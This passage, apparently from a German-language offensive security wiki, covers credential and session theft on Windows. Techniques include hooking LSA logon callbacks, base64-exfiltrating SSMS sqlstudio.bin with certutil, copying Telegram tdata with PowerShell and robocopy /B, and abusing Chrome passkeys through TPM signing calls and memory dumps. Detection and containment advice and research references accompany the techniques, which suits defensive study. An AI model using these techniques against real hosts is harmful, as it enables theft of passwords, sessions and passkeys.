Einige Tools erfassen **Klartext-Anmeldepasswörter** , indem sie den LSA-Anmelderückruf `LsaApLogonUserEx2` abfangen. Dabei wird der Rückruf des Authentifizierungspakets abgefangen oder umgeleitet, sodass Zugangsdaten **während der Anmeldung** (vor dem Hashing) erfasst und anschließend auf der Festplatte gespeichert oder an den Operator zurückgegeben werden. Dies wird üblicherweise mit einem Hilfsprogramm umgesetzt, das in LSA injiziert oder dort registriert wird und anschließend jedes erfolgreiche interaktive oder Netzwerk-Anmeldeereignis mit Benutzername, Domäne und Passwort protokolliert.<sup>[[1]](#references)</sup>

Hinweise zum Betrieb:
- Zum Laden des Hilfsprogramms in den Authentifizierungspfad sind lokale Administratorrechte oder SYSTEM-Rechte erforderlich.
- Erfasste Zugangsdaten werden nur bei einer Anmeldung sichtbar (je nach Hook bei einer interaktiven Anmeldung, einer RDP-, Dienst- oder Netzwerkanmeldung).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>In SSMS gespeicherte Verbindungsdaten (sqlstudio.bin)

SQL Server Management Studio (SSMS) speichert Verbindungsdaten in einer benutzerspezifischen Datei namens `sqlstudio.bin`. Spezielle Dump-Tools können die Datei analysieren und gespeicherte SQL-Zugangsdaten wiederherstellen. In Shells, die nur die Befehlsausgabe zurückgeben, wird die Datei häufig exfiltriert, indem sie in Base64 codiert und auf stdout ausgegeben wird.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Stellen Sie auf der Operatorseite die Datei wieder her und führen Sie das Dump-Tool lokal aus, um die Zugangsdaten wiederherzustellen:

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Diebstahl von Browsersitzungen und Cookies über das Chrome-DevTools-Protokoll

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Diebstahl von Telegram-Desktop-Sitzungen über `tdata`

Telegram Desktop speichert Autorisierungs- und Kontostatus in seinem Verzeichnis **`tdata`** . Eine kopierte Sitzung kann mit kompatiblen Tools geladen werden, um sich ohne Kontopasswort zu authentifizieren, solange die Autorisierung gültig ist; ist die Verschlüsselung lokaler Daten aktiviert, benötigt das Schadprogramm außerdem den Zugangscode. Eine authentifizierte Sitzung kann anschließend Identitätsdaten, Dialog- und Mitgliedschaftsmetadaten, Nachrichten und herunterladbare Medien offenlegen.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Entdeckung und Beschaffung

Durchsuchen Sie sowohl installierte als auch portable Verzeichnisstrukturen; die Namen von Microsoft-Store-Paketen variieren. Listen Sie daher Paketverzeichnisse auf, die `TelegramMessenge` enthalten, und untersuchen Sie deren Unterverzeichnis `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Wenn gewöhnliche Lesezugriffe fehlschlagen und das Prozesstoken **bereits enthält und aktiviert hat** `SeBackupPrivilege`, bietet der backupfähige Zugriff eine Ausweichmöglichkeit; er verschafft weder das Privileg noch erhöht er die Rechte des Prozesses. `CreateFileW` mit `FILE_FLAG_BACKUP_SEMANTICS` kann Backup-/Wiederherstellungssemantik anfordern und Dateisicherheitsprüfungen umgehen, wenn die erforderlichen Tokenprivilegien vorhanden sind. Das Flag allein hebt jedoch keine inkompatible Dateisperre auf.<sup>[[10]](#references)[[11]](#references)</sup>

Erstellen/lesen Sie bei aktuell gesperrten Dateien eine **Volume Shadow Copy**; bei durch ACLs blockierten Dateien verwendet `robocopy /B` den Backupmodus und umgeht Datei- und Verzeichnis-ACLs.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Ein auf Bandbreite bedachter Implantat kann zunächst nur das Dateipfadinventar übermitteln, eine Snapshot-ID sowie die bereits auf dem C2 gespeicherten Pfade erhalten und nur fehlende Dateien hochladen. Daher können kleine inkrementelle Übertragungen nach der rekursiven Auflistung von `tdata` dennoch auf einen erfolgreichen Diebstahl der Sitzung hindeuten.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Erkennung und Eindämmung

Korrelieren Sie den rekursiven Zugriff eines Nicht-Telegram-Prozesses auf `tdata` mit der Aktivierung von `SeBackupPrivilege`, Dateiöffnungen mit Backupsemantik, VSS-Aktivitäten oder einem untergeordneten Prozess `robocopy.exe` mit `/B`. Suchen Sie außerdem nach einer raschen Auflistung von `%APPDATA%` und `%LOCALAPPDATA%\Packages`, auf die ausgehende Verbindungen desselben Prozesses folgen. Verwenden Sie nach einer Kompromittierung **Einstellungen → Geräte** (oder **Datenschutz und Sicherheit → Aktive Sitzungen**), um unbekannte Sitzungen zu beenden. Das Aktivieren der zweistufigen Verifizierung allein widerruft keine bereits gestohlene Autorisierung.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Diebstahl von Passkeys / WebAuthn-Anmeldedaten aus Chrome unter Windows

Wenn auf einem Windows-Host mit **Chrome + synchronisierten Passkeys im Google Passwortmanager** Codeausführung als **betroffener Benutzer** erreicht wird, sind Passkeys ein interessantes Ziel nach der Ausnutzung – auch **ohne Administrator-/SYSTEM-Rechte**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Interessante lokale Artefakte

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** speichert protobuf-codierte Datensätze vom Typ **`WebauthnCredentialSpecifics`** . Ein Prozess desselben Benutzers kann die **RP-ID**, den **Benutzernamen**, die **Anmeldedaten-ID** und verschlüsseltes Material des privaten Schlüssels für synchronisierte Passkeys auflisten.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** speichert den lokalen Geräteeinschreibungsstatus, etwa **`wrapped_identity_private_key`** und das verpackte Geheimnis, mit dem synchronisierte Anmeldedaten wiederhergestellt werden.<sup>[[4]](#references)</sup>

Schnelle Ersteinschätzung:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPM-gebundene Schlüsselblobs lassen sich weiterhin als lokale Signier-Orakel missbrauchen

Wenn der Browser einen TPM-gestützten Identitätsschlüssel als **`NCRYPT_OPAQUE_KEY_BLOB`** exportiert und dieses Blob in einem für den Benutzer zugänglichen Zustand speichert, muss die Malware den Rohschlüssel **nicht** extrahieren. Sie kann das Blob einfach auf **demselben Computer** erneut importieren und das lokale TPM auffordern, vom Angreifer kontrollierte Daten zu signieren:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Das bedeutet: **Die Hardwarebindung verhindert den Export auf ein anderes Gerät, nicht jedoch die Verwendung durch denselben Benutzer auf dem kompromittierten Endpunkt**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Praktische Missbrauchswege

1. **Weiterleitung von Passkeys / Geräteidentität**<sup>[[4]](#references)</sup>
   - `WebauthnCredentialSpecifics` aus Chromes LevelDB auflisten.
   - Eine Passkey-Anmeldung starten und eine neue WebAuthn-Challenge abrufen.
   - Den gestohlenen `wrapped_identity_private_key`-Blob auf dem TPM des Opfers verwenden, um die Bindung der Cloud-Authentifikator-Anfrage zu signieren.
   - Die zurückgegebene Assertion an die vertrauende Partei weiterleiten.
   - Dies ist besonders wertvoll, wenn die RP `userVerification=preferred` akzeptiert oder es versäumt, Assertions mit **`UV=0`** zurückzuweisen.
2. **Ausstehende Übernahme des UV-Schlüssels**<sup>[[4]](#references)</sup>
   - Eine erneute Registrierung erzwingen, indem `passkey_enclave_state` gelöscht oder eine gültige signierte `device/forget`-Operation gesendet wird.
   - Bleibt das Gerät nach der Registrierung im Zustand **`uv_key_pending`**, einen vom Angreifer kontrollierten öffentlichen UV-Schlüssel registrieren.
   - Prüft der Anbieter die Attestierung bzw. den Ursprung in sicherer Hardware für den neuen UV-Schlüssel nicht, werden spätere Signaturen des Angreiferschlüssels als **`UV=1`** behandelt.
3. **Diebstahl des Master-Secrets / der SDS-Wiederherstellung**<sup>[[4]](#references)</sup>
   - Eine Wiederherstellung oder erneute Verknüpfung erzwingen, damit Chrome das Master-Secret der synchronisierten Passkeys abruft.
   - Auf die Neuerstellung/Änderung von `passkey_enclave_state` achten und dann den Chrome-Speicherabbild auslesen, solange das Klartext-**Sicherheitsdomänen-Secret (SDS)** im Speicher liegt.
   - Die wiederhergestellte SDS verwenden, um die verschlüsselten Felder in jedem `WebauthnCredentialSpecifics`-Datensatz zu entschlüsseln und portable private WebAuthn-Schlüssel wiederherzustellen.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR- / Erkennungsideen

- **Löschung/Neuerstellung** von `passkey_enclave_state` überwachen.<sup>[[4]](#references)</sup>
- Bei ungewöhnlichen Zugriffen nicht zum Browser gehörender Prozesse auf Chromes **`Sync Data\LevelDB`** alarmieren.
- Bei **Chrome-Speicherabbildern** oder verdächtigen prozessübergreifenden Speicherzugriffen alarmieren.
- Wiederholte Aufforderungen zur Eingabe der **Wiederherstellungs-PIN des Google Passwort-Managers** oder unerwartete erneute Registrierungen untersuchen.
- Beachten, dass WebAuthn-**`signCount`** bei synchronisierten Passkeys oft nicht hilfreich ist, da der Wert konstant bleiben kann; die klassische Klonerkennung ist daher unzuverlässig.
## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Unit 42 – Eine Untersuchung jahrelang unentdeckter Operationen gegen hochwertige Sektoren](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: Word-VBA-Makro-Phishing über SMTP → Entschlüsselung von hMailServer-Anmeldedaten → Veeam CVE-2023-27532 zu SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Im Inneren von Ink Dragon: Das Relay-Netzwerk und die Abläufe einer verdeckten Offensivoperation aufgedeckt](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Den Passkey überwinden: Eine neue Angriffsfläche bei passwortloser Authentifizierung](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG-Schlüsselspeicher](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hacking Windows: Angriffe auf Microsoft-Systeme und -Netzwerke](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Wie der Active-Directory-Datenspeicher wirklich funktioniert: Einblicke in NTDS.dit (Teil 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com – Passwörter aus dem Remote-Lsass-Dump auslesen](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho erweitert sein Cyber-Spionage-Arsenal mit dem Still-Toolkit](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW-Funktion und `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy-Backupmodus `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram-FAQ – aktive Sitzungen beenden](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard und Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Schutz und Verwaltung von Anmeldeinformationen](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz – unterstützte Eingaben und Schnellstart](https://github.com/nikaiw/VMkatz)
- [18] [0xdf – HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC und Covert: Neuartige HTTP/3-basierte RATs zielen auf Regierungen in Südostasien ab](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
